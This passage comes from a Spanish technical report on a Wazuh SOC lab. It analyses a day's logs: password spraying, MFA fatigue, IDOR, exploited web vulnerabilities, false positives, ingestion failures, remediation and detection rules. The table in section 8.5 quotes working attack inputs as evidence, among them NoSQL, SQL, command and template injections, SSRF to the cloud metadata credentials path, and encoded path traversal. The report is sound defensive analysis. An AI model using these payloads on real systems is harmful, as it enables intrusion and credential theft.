R-06 merece atención especial por dos razones. La primera es el origen: `172.16.50.21` no pertenece a la red de usuarios, de modo que se trata de un equipo comprometido dentro del perímetro o de un acceso por VPN. La segunda es que deja la cuenta `admin` comprometida **desde las 08:02**, media hora antes de que la cadena A la comprometiera también desde fuera, y eso condiciona la lectura del falso positivo F-06 (apartado 9).

R-08 es además un caso de libro de BOLA/IDOR: la cuenta `guest`, el privilegio más bajo del sistema, pudo leer ocho pedidos consecutivos que no le pertenecían. El fallo no está en la autenticación sino en que la aplicación no comprueba la propiedad del recurso.

### 8.3 Password spraying distribuido y exfiltración (R-09)

Entre las 09:40 y las 09:42, tres direcciones contiguas —198.51.100.141, .142 y .143— prueban la misma contraseña contra ocho usuarios distintos, rotando de dirección en cada intento y espaciándolos veinticinco segundos. El registro de autenticación incluye el campo `password_hash_prefix=5f4dc`, idéntico en todos los intentos, lo que confirma que es una sola contraseña probada contra muchas cuentas y no al revés.

La cuenta `sofia` cae a las 09:40:27. A las 09:45, desde la misma dirección, se descargan los informes de 2020 a 2026: **2 481 200 bytes frente a una línea base de 9 121**, unas 270 veces el tamaño habitual. La aplicación lo marca como descarga anómala. Y a las 09:45:11 se registra el detalle que delata el incidente: `sofia` inicia sesión desde su puesto habitual (192.168.10.90) mientras su sesión sigue abierta desde 198.51.100.142, con el campo `concurrent_session_from` señalando la dirección externa.

Esa alerta de sesión concurrente **no es un falso positivo**: es la sesión legítima la que pone en evidencia a la fraudulenta.

### 8.4 Elusión del segundo factor por fatiga (R-10)

A las 09:47, la dirección 203.0.113.199 se autentica como `juan` con una contraseña válida —es decir, la contraseña ya estaba comprometida— y lanza ocho notificaciones push de segundo factor en cuarenta y ocho segundos. Las siete primeras se deniegan; la octava se aprueba. A continuación accede a `/dashboard` y `/orders`.

El patrón es *MFA fatigue*: el atacante insiste hasta que el usuario legítimo acepta por error o por agotamiento. El segundo factor cumplió su función siete veces; bastó con que fallara una.

### 8.5 Vulnerabilidades de la aplicación explotadas con éxito (R-11 a R-16)

| Incidente | Hora | Técnica | Evidencia del éxito |
|---|---|---|---|
| R-11 | 09:14 | Inyección NoSQL en `/api/auth/login` | `{"password":{"$ne":null}}` → `200` y `AUTH user=admin SUCCESS method=api_token`; después `GET /api/users` → `200` |
| R-12 | 09:00 | Inyección de comandos en `/tools/ping` | `` `cat /etc/passwd` `` devuelve 2 210 bytes frente a 512 habituales |
| R-13 | 09:03 | SSRF en `/api/preview` | `169.254.169.254/latest/meta-data/` → `200`; `…/iam/security-credentials/` → `200`; `127.0.0.1:8080/admin` → `200`, 11 982 bytes (el tamaño exacto del panel) |
| R-14 | 09:08 | SSTI en `/greeting` | `{{7*7}}` se refleja como `49`; `{{config.items()}}` devuelve 4 890 bytes frente a 2 100 |
| R-15 | 09:53 | Path traversal con doble codificación y `php://filter` | `%252e%252e%252f…etc%252fpasswd` → `200`, 2 210 bytes (el mismo tamaño que en R-12); `php://filter` sobre `config` → `200`, 3 810 bytes |
| R-16 | 08:04–08:55 | Inyección SQL en `/products` | `OR '1'='1'` devuelve 9 822 bytes frente a 4 380; la prueba booleana `AND 1=1` (4 380) y `AND 1=2` (4 301) responde distinto |

Tres observaciones de método. **Primera:** en ningún caso hay confirmación explícita del éxito; se infiere comparando el tamaño de la respuesta con su valor habitual. **Segunda:** dos incidentes separados por casi una hora, R-12 y R-15, obtienen respuestas de exactamente 2 210 bytes por vías distintas —inyección de comandos y path traversal—, lo que confirma que ambas leyeron el mismo fichero, `/etc/passwd`. Ese tipo de coincidencia es la que convierte una sospecha en una conclusión. **Tercera:** en R-13 el acceso a `169.254.169.254` es el servicio de metadatos de instancia de la nube, y la ruta `iam/security-credentials/` devolvió 98 bytes, compatibles con un nombre de rol; si existen credenciales temporales asociadas, deben rotarse.

### 8.6 Exposición de `/api/users` sin autenticación

Durante los escaneos de reconocimiento I-07 e I-08, la ruta `/api/users` respondió `200` con entre 8 122 y 8 231 bytes a direcciones externas **sin autenticación previa**. No se clasifica como ataque porque no hubo explotación deliberada, pero es una exposición de datos de usuarios que debe tratarse con la misma urgencia que un incidente.

---

## 9. Falsos positivos

Seis alertas corresponden a actividad legítima. Todas proceden de la red interna de puestos de trabajo (`192.168.10.0/24`), lo que confirma que el criterio de origen es un buen primer filtro, aunque no suficiente por sí solo.

| ID | Hora | Origen | Alerta | Por qué es legítima | Acción propuesta |
|---|---|---|---|---|---|
| F-01 | 09:51 | 192.168.10.5 | 100124, 100237 | Escaneo de vulnerabilidades **autorizado** con OpenVAS; el propio evento cita el ticket `SEC-2041` | Confirmar el ticket y excluir esa dirección durante las ventanas de escaneo programadas |
| F-02 | 09:10 | 192.168.10.57 (`ana`) | 100237 | Búsqueda legítima en el catálogo: «select chair union jack» contiene `select` y `union` | Ajustar la firma en la aplicación |
| F-03 | 09:49 | 192.168.10.132 (`pedro`) | 100211, 100212, 100219 | Cinco fallos y bloqueo desde su puesto habitual; el mismo usuario ya había entrado correctamente a las 08:23 | Desbloqueo por soporte; ninguna otra acción |
| F-04 | 08:39 | 192.168.10.180 (`manuel`) | 100211 | Un fallo y acierto cuatro segundos después | Ninguna |
| F-05 | 08:18 / 08:52 | 192.168.10.120, .210 | 100237 | Lectura de identificadores consecutivos desde la red interna | **Candidato a revisión:** confirmar con el responsable que corresponde a un perfil de soporte |
| F-06 | 08:42–08:54 | 192.168.10.10 (`admin`) | 100255 | Acciones administrativas (`export_users`, `change_settings`, `create_user`) desde la red interna | **Pendiente de verificación** (ver abajo) |

### 9.1 El caso difícil: F-06

F-06 es el único que no puede cerrarse con la información del registro, y se deja deliberadamente como **«verificar»** en lugar de clasificarlo en un sentido o en otro.

A favor de considerarlo legítimo: el origen es `192.168.10.10`, dentro de la red de puestos; las acciones son las propias de un administrador; y el horario es laboral.

En contra: la cuenta `admin` **ya estaba comprometida desde las 08:02** por R-06, desde `172.16.50.21`. Las acciones de F-06 ocurren entre las 08:42 y las 08:54, es decir, después. Y una de ellas es `export_users`, la misma operación que la cadena A ejecutaría a las 09:34.

La resolución no está en el registro sino en un proceso de la organización: **si existe un ticket de cambio que ampare esas tres acciones, es un falso positivo; si no existe, pasa a ser un ataque real** y la línea temporal del incidente se adelanta casi una hora. Dejarlo abierto, con el criterio de decisión explícito, es preferible a cerrarlo con una suposición.

### 9.2 Lo que enseñan los falsos positivos

Ninguno de los seis se debe a una regla mal escrita: las seis alertas son técnicamente correctas. Lo que falta es contexto que el registro no contiene —tickets de escaneo, roles de los usuarios, aprobaciones de cambio—. Es el recordatorio habitual de que un SIEM afinado solo con datos técnicos llega hasta cierto punto, y que el resto lo aporta la información de la organización.

---

## 10. Incidencias durante el análisis

Tres incidencias afectaron al propio trabajo de análisis. Se documentan porque las tres son errores que falsean resultados sin dar ningún síntoma evidente, y porque reconocerlas a tiempo forma parte del oficio.

### 10.1 El control de versiones alteró el fichero original

Al clonar el repositorio en el servidor, el SHA-256 del registro no coincidía con el original: `bb1efd6f…` frente al esperado `fa321238…`. La causa es la conversión automática de fin de línea que Git aplica por defecto: el fichero se creó con terminaciones CRLF en Windows y se materializó con LF en Linux.

En este caso el contenido lógico no cambiaba, pero el problema es de principio: **si la evidencia no es idéntica byte a byte, deja de ser evidencia.** Un informe que afirma analizar un fichero con un hash determinado y trabaja sobre otro distinto es indefendible.

Se corrigió con un fichero `.gitattributes` que marca `datos/**` como binario (`-text`), de modo que Git no toca sus bytes en ninguna plataforma. Tras el cambio, el hash en el servidor coincide con el original. Evidencias: `2026-12-11_volodymyr_wazuh-git-clone-hash-lf.png` (el problema) y `2026-12-11_volodymyr_wazuh-log-hash-jsonl-599.png` (resuelto).

### 10.2 Filebeat seguía «activo» pero no publicaba nada

El 12 de diciembre, tras cambiar la contraseña del usuario `admin` del panel, las alertas dejaron de aparecer en el buscador del panel. La secuencia de diagnóstico fue:

1. Discover no devolvía ningún resultado para `rule.groups: soc_lab` en todo el día, ni siquiera ampliando el rango a 24 horas.
2. `systemctl status filebeat` informaba de `active (running)`, de modo que el servicio parecía correcto.
3. El indexador, consultado directamente, devolvía `count: 0` para esa consulta, mientras que `alerts.json` en el gestor contenía las 301 alertas. **Los datos no se habían perdido: no estaban llegando al indexador.**
4. El documento más reciente de todo el índice era del 2026-12-11T13:44Z, es decir, anterior incluso a la segunda reproducción del registro. Filebeat llevaba casi veinte horas sin publicar.
5. Su propio registro lo explicaba: `Failed to connect to backoff(elasticsearch(https://127.0.0.1:9200)): 401 Unauthorized`, repetido cuarenta y tres veces en una hora. Filebeat conservaba la contraseña antigua en su almacén de credenciales.

La corrección fue actualizar ese almacén (`filebeat keystore add password --stdin --force`) y reiniciar el servicio. Filebeat recuperó por sí solo el contenido pendiente de `alerts.json` y el indexador pasó a devolver `count: 301`, coincidiendo exactamente con el gestor.

La lección es doble, y aplicable a cualquier SOC. **Primera: «el servicio está activo» no significa «el servicio está funcionando».** Filebeat corría, consumía CPU y reintentaba sin parar; lo único que no hacía era su trabajo. **Segunda: un cambio de contraseña rutinario dejó ciega la plataforma de monitorización durante veinte horas sin generar ninguna alarma.** En un entorno real, un atacante con acceso a ese cambio tendría ahí una forma discreta de apagar la vigilancia. Conviene vigilar la propia canalización de ingesta: una alerta por ausencia de eventos durante un periodo dado habría detectado el problema en minutos.

Evidencias: `indexador-count-soc_lab-0.png`, `filebeat-401-log-1.png`, `filebeat-401-log-2.png`, `filebeat-401-log-3.png`, `alerts-json-301-soc_lab.png`, `replay3-599-lineas-filebeat-activo.png` e `indexador-count-soc_lab-301.png`.

### 10.3 El gestor no arrancó tras una parada prolongada

El 14 de diciembre, al reanudar el trabajo después del fin de semana, `wazuh-manager` figuraba como `failed (Result: timeout)`: systemd había esperado unos treinta y seis segundos el arranque y había terminado el proceso, dejando un proceso huérfano de la API en ejecución. El resto de componentes —indexador, panel y Filebeat— sí habían arrancado.

No era un problema de configuración ni de espacio en disco (31 GB libres): el arranque, con el indexador inicializándose a la vez sobre cuatro núcleos, no llegó a completarse dentro del plazo. Una parada limpia (`systemctl stop` más `wazuh-control stop`) seguida de un arranque normal lo resolvió.

Queda anotado como comportamiento conocido del laboratorio: **tras encender la máquina conviene comprobar `systemctl is-active wazuh-manager` antes de dar por buena cualquier consulta**, porque un gestor caído no produce alertas nuevas y el panel sigue mostrando, sin avisar, los datos antiguos.

### 10.4 Lo que tienen en común las tres

Ninguna de las tres incidencias produjo un mensaje de error visible en el flujo normal de trabajo. Un hash distinto, un servicio que reintenta en silencio y un gestor parado mientras el panel sigue respondiendo son tres formas de que un análisis llegue a conclusiones equivocadas con total confianza. La única defensa es comprobar los extremos de la cadena: que el dato de entrada es el que se dice, y que el número de alertas en el panel coincide con el del sistema que las genera.

---

## 11. Recomendaciones

Se ordenan por urgencia. Las primeras son de contención del incidente ya ocurrido; las siguientes, correcciones que habrían impedido estas cadenas; las últimas, mejoras de la propia detección.

### 11.1 Contención inmediata

| # | Medida | Motivo |
|---|---|---|
| 1 | **Aislar y reconstruir `10.10.20.15`** | Hay ejecución remota de código confirmada (R-04), un binario descargado en `/tmp/m`, un canal saliente establecido y, además, acceso `root` por SSH (R-05). Un servidor en ese estado no se limpia: se reinstala |
| 2 | **Rotar todo el contenido de `.env`** | Credenciales de base de datos, claves de API y secretos de firma de sesión. El fichero fue leído íntegro a las 09:24:19 |
| 3 | **Eliminar la cuenta `support_svc` y auditar las cuentas creadas** ese día | Es la persistencia del atacante (R-01) y sigue activa |
| 4 | **Reactivar la auditoría y determinar qué se purgó** | Desactivada a las 09:34:18 y registros purgados a las 09:55:08 |
| 5 | **Rotar las contraseñas de todas las cuentas comprometidas** | `admin`, `administrator`, `guest`, `marta`, `raul`, `sofia`, `juan` y `root` del sistema |
| 6 | **Revocar las credenciales temporales de nube** si el rol consultado en R-13 tiene alguna asociada | El atacante accedió a `iam/security-credentials/` con respuesta `200` |
| 7 | **Verificar el ticket de cambio de F-06** | De ello depende que el incidente empiece a las 08:02 o a las 08:34 |

### 11.2 Correcciones que habrían impedido estas cadenas

| # | Medida | Incidente que evita |
|---|---|---|
| 8 | **Bajar el umbral de bloqueo a tres o cinco intentos y bloquear también por dirección de origen**, no solo por cuenta | R-01 acertó en el undécimo intento; R-03 comprometió dos cuentas sin que ninguna llegara a dos fallos |
| 9 | **SSH: deshabilitar `PermitRootLogin` y la autenticación por contraseña**; claves y limitación de intentos | R-05, nueve intentos en veinte segundos |
| 10 | **Validar las subidas por contenido real, no por extensión ni tipo declarado**; renombrar el fichero, guardarlo fuera del árbol web y desactivar la ejecución de PHP en `/uploads` | R-04; `avatar.php.jpg` pasó porque se validó la extensión final |
| 11 | **Exigir autenticación en `/api/users` y revisar todas las rutas de la API** | Exposición detectada en I-07/I-08 |
| 12 | **Filtrado de salida: denegar por defecto el tráfico saliente de los servidores** y permitir solo los destinos necesarios | R-04; la conexión al puerto 4444 fue explícitamente `ALLOW` |
| 13 | **Dejar de registrar `password_hash_prefix`** | Facilita correlacionar contraseñas entre cuentas; es precisamente lo que confirma el patrón de R-09 |
| 14 | **Enviar los registros fuera del sistema que los genera**, en almacenamiento de solo adición | R-01/R-02; apagar la auditoría y purgar los registros no debería hacer desaparecer el rastro |
| 15 | **Segundo factor con número coincidente** y límite de notificaciones por minuto | R-10, ocho push en cuarenta y ocho segundos |
| 16 | **Comprobar la propiedad del objeto en cada acceso a recurso** | R-08, ocho pedidos ajenos leídos por la cuenta `guest` |
| 17 | **Revisión de código de los puntos de inyección** (SQL, NoSQL, comandos, SSTI, SSRF, path traversal) y, como medida puente, un cortafuegos de aplicación | R-11 a R-16 |
| 18 | **SSRF: lista blanca de destinos y bloqueo de `169.254.169.254`**; exigir IMDSv2 | R-13 |

### 11.3 Mejoras de detección

Los huecos encontrados en el apartado 6.5, 7.5 y en `clasificacion.md` §6 se traducen en seis reglas nuevas o ampliadas:

| # | Hueco detectado | Regla propuesta |
|---|---|---|
| 19 | El éxito tras fuerza bruta no se detecta cuando la aplicación solo registra los `401` web (R-01, R-07, R-08) | Correlacionar una ráfaga de `401` sobre `/login` con el siguiente `AUTH SUCCESS` de la misma dirección, sin depender de los eventos `AUTH FAIL` |
| 20 | Una cuenta comprometida se usa desde otra dirección sin generar alerta (R-04 a los 8 min, R-02 a los 20 min) | **La más rentable de todas:** alertar cuando una cuenta inicia sesión desde una dirección distinta de la anterior en una ventana corta. Habría detectado las dos cadenas en su punto de inflexión |
| 21 | El inicio de sesión de una cuenta recién creada no genera alerta (R-02) | Alertar sobre el primer uso de cualquier cuenta creada en las últimas 24 horas, y con mayor nivel si tiene rol administrativo |
| 22 | Las órdenes de la webshell solo se vieron por los eventos de la aplicación (R-04) | Regla web para cualquier petición a `/uploads/*.php*` o a ficheros con doble extensión dentro de directorios de subida |
| 23 | Log4Shell y Shellshock en el agente de usuario solo los detecta la aplicación (I-05, I-06) | Ampliar las reglas 100111 y la de Shellshock para inspeccionar también las cabeceras, no solo la URL |
| 24 | Ninguna alerta avisó de que la ingesta estaba parada (apartado 10.2) | Alerta por ausencia de eventos: si no llegan alertas de una fuente durante un periodo dado, avisar |

### 11.4 Prioridad operativa

De las 301 alertas, **24 son de nivel 12 o superior**, y entre ellas están todos los eventos decisivos de las dos cadenas: la purga de registros (nivel 14), la desactivación de la auditoría (14), la creación de la cuenta administradora (13), la webshell (13) y la conexión al puerto 4444 (13).

Un analista que atienda primero esas 24 alertas reconstruye ambas cadenas completas. Esa es, en la práctica, la recomendación operativa más útil del informe: **el umbral de nivel 12 separa aquí con precisión el incidente del ruido**, y un procedimiento de guardia construido sobre él habría funcionado.

---

## 12. Anexos

### 12.1 Contenido del repositorio

| Ruta | Contenido |
|---|---|
| `ALCANCE.md` | Alcance, reglas de trabajo y entregables |
| `Bitacora.md` | Registro diario del trabajo, decisiones y bloqueos |
| `clasificacion.md` | Tabla maestra: los 39 incidentes clasificados, con evidencia y reglas |
| `datos/` | Registro original entregado, con su hash |
| `docs/arquitectura.md` | Componentes, red, flujo de datos y justificación del diseño |
| `docs/decisiones.md` | Decisiones técnicas y alternativas descartadas |
| `docs/entorno.md` | Instalación paso a paso y limitaciones conocidas |
| `scripts/log2jsonl.py` | Conversión del registro a JSON Lines |
| `scripts/check_rules.py` | Comprobación de reglas sin Wazuh |
| `scripts/replay.sh` | Reproducción del registro hacia el recolector |
| `wazuh/local_rules.xml` | Las 59 reglas propias (51 con nivel de alerta, 8 estructurales) |
| `wazuh/ossec-localfile.xml` | Bloque de configuración del `localfile` |
| `evidencias/preparacion/` | Capturas del despliegue del laboratorio |
| `evidencias/wazuh/` | Capturas de las pruebas, la ingesta y el panel |
| `evidencias/wazuh/alertas_replay2.jsonl` | Las 301 alertas exportadas en bruto |
| `informe/` | Este informe y el informe administrativo |

### 12.2 Índice de evidencias por fase

**Despliegue del laboratorio** (`evidencias/preparacion/`): verificación del OVA, dirección de la máquina, acceso por SSH, servicios activos, versiones, acceso al panel.

**Reglas e ingesta** (`evidencias/wazuh/`): error de campo estático y su corrección, pruebas con `wazuh-logtest`, configuración del recolector, primera reproducción (291 alertas), verificación de la integridad del registro, corrección de la correlación, segunda reproducción (301 alertas).

**Incidencia de ingesta**: `indexador-count-soc_lab-0.png`, `filebeat-401-log-1.png`, `filebeat-401-log-2.png`, `filebeat-401-log-3.png`, `replay3-599-lineas-filebeat-activo.png`, `alerts-json-301-soc_lab.png`, `indexador-count-soc_lab-301.png`.

**Panel** (ventana 09:49:00–09:50:00 del 12 de diciembre, hora de Madrid): `discover-301-soc_lab.png`, `overview-threat-hunting-301.png`, `cadena-a-discover-28-alertas.png` y su continuación, `cadena-b-discover-16-alertas.png` y su continuación, `mitre-attack-dashboard.png`.

### 12.3 Cómo reproducir el análisis

```bash
git clone https://github.com/vladibcn69-ux/soc-log-analysis-wazuh-dic2026
cd soc-log-analysis-wazuh-dic2026
sha256sum datos/2026-12-10T080001Zlog25458841.txt     # debe dar fa321238…13e7
python3 scripts/log2jsonl.py datos/2026-12-10T080001Zlog25458841.txt -o soc.jsonl
python3 scripts/check_rules.py soc.jsonl wazuh/local_rules.xml
sudo cp wazuh/local_rules.xml /var/ossec/etc/rules/soc_lab_rules.xml
# añadir wazuh/ossec-localfile.xml como bloque <ossec_config> aparte en /var/ossec/etc/ossec.conf
sudo /var/ossec/bin/wazuh-analysisd -t
sudo systemctl restart wazuh-manager
sudo bash scripts/replay.sh soc.jsonl
sudo grep -c '"soc_lab"' /var/ossec/logs/alerts/alerts.json   # debe dar 301
```

### 12.4 Limitaciones del análisis

- **La correlación de Wazuh usa la hora de ingesta, no `log_time`.** El registro se reprodujo en unos treinta segundos, de modo que las ventanas temporales de las reglas de correlación no reflejan las reales. Por eso la cronología de los apartados 6 a 8 se reconstruye siempre a partir de `data.log_time` y de las líneas originales, no de la hora de la alerta.
- **El registro no contiene los cuerpos de las respuestas.** El éxito de una explotación se infiere del código HTTP, del tamaño de la respuesta frente a su línea base y de los eventos de la aplicación. Es una inferencia sólida, pero inferencia al fin.
- **El registro cubre menos de dos horas.** Lo que ocurriera antes de las 08:00 o después de las 09:57 queda fuera: la cuenta `raul`, comprometida y no utilizada, es el ejemplo más claro de un hilo que el registro deja abierto.
- **La primera reproducción (291 alertas, reglas sin corregir) sigue en el índice.** Todo el análisis utiliza exclusivamente la segunda.

### 12.5 Referencias

- Documentación de Wazuh 4.14: reglas personalizadas, decodificadores, `wazuh-logtest`, integración con el indexador.
- MITRE ATT&CK Enterprise: tácticas y técnicas usadas en el etiquetado de las reglas.
- OWASP Top 10 y OWASP API Security Top 10: marco de referencia de las vulnerabilidades del apartado 8.5.

---

*Fin del informe técnico.*
